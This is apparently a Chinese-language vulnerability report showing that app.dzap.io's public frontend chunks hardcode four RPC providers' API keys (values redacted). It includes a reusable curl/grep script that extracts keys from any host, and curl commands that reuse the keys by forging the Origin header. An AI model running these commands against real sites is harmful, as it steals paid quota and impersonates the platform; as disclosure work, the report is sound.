# app.dzap.io 前端 chunk 明文硬编码四家 RPC 服务商密钥（Alchemy / Ankr / ZAN / dRPC）

## 一句话
目标 Next.js 前端的公开 chunk（`/_next/static/chunks/<hash>.js`，无需鉴权）里以明文常量硬编码四家 JSON-RPC 服务商的 API key，并拼进 `rpcProviders` 的 url。实测全部可被任意来源复用：Alchemy/Ankr/ZAN 只靠**可任意伪造的 `Origin: https://app.dzap.io`** 头即放行，dRPC **完全不校验 Origin**。可盗用其付费/配额额度，并以平台身份对链上发起任意查询类 RPC。

## 前置条件
- 目标 443 可达（本次为 Vercel 托管，`x-powered-by: Next.js` / `server: Vercel`）
- 无需任何账号/凭据
- chunk 路径从页面 HTML 的 `<script src>` 直接取（文件名 hash 随构建变化）

## 复现步骤

### 0) 取 chunk 清单
```
GET https://app.dzap.io/trade
→ 200；HTML 内 40+ 个 /_next/static/chunks/*.js?dpl=dpl_<deployment> script 标签
```

### 1) 下载 chunk 并定位密钥（key 随构建轮换、必须现取；本条历史值已脱敏）
```
GET https://app.dzap.io/_next/static/chunks/<hash>.js
→ 200（无需鉴权）。正文命中四组常量：

  xW = "<REDACTED_ALCHEMY_KEY>"                                 → ALCHEMY_KEY
  xK = "<REDACTED_ANKR_KEY_1>,<REDACTED_ANKR_KEY_2>"            → ANKR_KEY（2 把）
  xV = "<REDACTED_ZAN_KEY_1>,<REDACTED_ZAN_KEY_2>"              → ZAN_KEY（2 把）
  xq = "<REDACTED_DRPC_KEY>"                                    → DRPC_KEY

拼装逻辑：xX = {ALCHEMY_KEY, BLASTAPI_KEY, ANKR_KEY, ZAN_KEY, DRPC_KEY}
命中 keyRequired 的 rpcProviders 时拼 `${e.url}/${t}`
```

一键提取（换 host 即用）：
```
H=https://<host>
curl -sS --noproxy '*' "$H/trade" -o idx.html
for c in $(grep -oE '/_next/static/chunks/[A-Za-z0-9._~-]+\.js' idx.html | sort -u); do
  curl -sS --noproxy '*' "$H$c" -o "c_$(basename $c)"
done
grep -nE 'ALCHEMY_KEY|ANKR_KEY|ZAN_KEY|DRPC_KEY|rpcProviders|keyRequired' c_*.js | head -50
```

### 2) 逐家验活（全部只读 eth_blockNumber）
```
# Alchemy：必须伪造 Origin（Origin 校验可被任意客户端绕过）
curl -sS --noproxy '*' -H 'Content-Type: application/json' -H 'Origin: https://app.dzap.io' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}' \
  "https://eth-mainnet.g.alchemy.com/v2/<ALCHEMY_KEY>"
→ 200 {"jsonrpc":"2.0","id":1,"result":"0x192d177"}

# 阴性对照：同一把 key 去掉 Origin
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}' \
  "https://eth-mainnet.g.alchemy.com/v2/<ALCHEMY_KEY>"
→ 403 {"error":{"code":-32600,"message":"Unspecified origin not on whitelist."}}

# Ankr
curl -sS --noproxy '*' -H 'Content-Type: application/json' -H 'Origin: https://app.dzap.io' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}' \
  "https://rpc.ankr.com/eth/<ANKR_KEY>"
→ 200；无 Origin → 403 {"code":-32079,"message":"Origin not allowed"}

# ZAN
curl -sS --noproxy '*' -H 'Content-Type: application/json' -H 'Origin: https://app.dzap.io' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}' \
  "https://api.zan.top/node/v1/eth/mainnet/<ZAN_KEY>"
→ 200；无 Origin → 403 "auth check error; request origin required"

# dRPC：连 Origin 都不需要（影响最重的一把）
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_blockNumber","params":[]}' \
  "https://lb.drpc.org/ethereum/<DRPC_KEY>"
→ 200 {"id":1,"jsonrpc":"2.0","result":"0x192d178"}
```

## 判据
1. chunk 返回 200 且正文有明文 key 常量（非占位符、非已吊销）
2. 带正确 Origin → 200 + 真实区块高度（十六进制，随时间递增）
3. **同一把 key** 去掉 Origin → 403，且错误文案明确指向 origin 校验（Alchemy `Unspecified origin not on whitelist.` / Ankr `Origin not allowed` / ZAN `request origin required`）→ 证明拦截点就是可伪造头，不是 key 失效
4. dRPC 不带任何 Origin → 200

## 影响与边界
- 四家 key 均属付费/配额型 RPC 服务 → 盗用计费额度、以平台身份发起任意 `eth_call` / `eth_getLogs` 等查询
- 三家的「来源限制」无签名、无绑定，只需一个 HTTP 头即可通过 → 防护强度归零
- 同 chunk 还可见 WalletConnect ProjectId 与本站自研 ApiKey（后者实测对本站主 API 无鉴权增益：带与不带均 200），不计入主结论
- 边界：本条只做只读 `eth_blockNumber` 验活，未做任何写操作；不要在他人配额上跑批量/重放

## 失败常见原因
- chunk hash 随构建变化 → 必须从 HTML 现取，别抄历史文件名
- 目标改成服务端注入 key（BFF 代理）时，客户端 chunk 里只剩占位符 → 该路线不成立
- 出口 IP 被判高危 → RPC 网关直接 429/403（可能无 body 或 Cloudflare 挑战）→ 换干净出口再判
- key 已被轮换/吊销 → 返回 401/429；此时只能证明历史泄露，不能证明现网可复用
- 只看「不带 Origin 被拒」就判死 → 必须做「带 Origin 的阳性对照」，否则会把"仅头校验"误判成"限制有效"

## 证伪条件
换一个非站点 Origin 仍被拒、且去掉 Origin 也拒，或 key 返回 429/401 → 来源限制有效，本条不成立。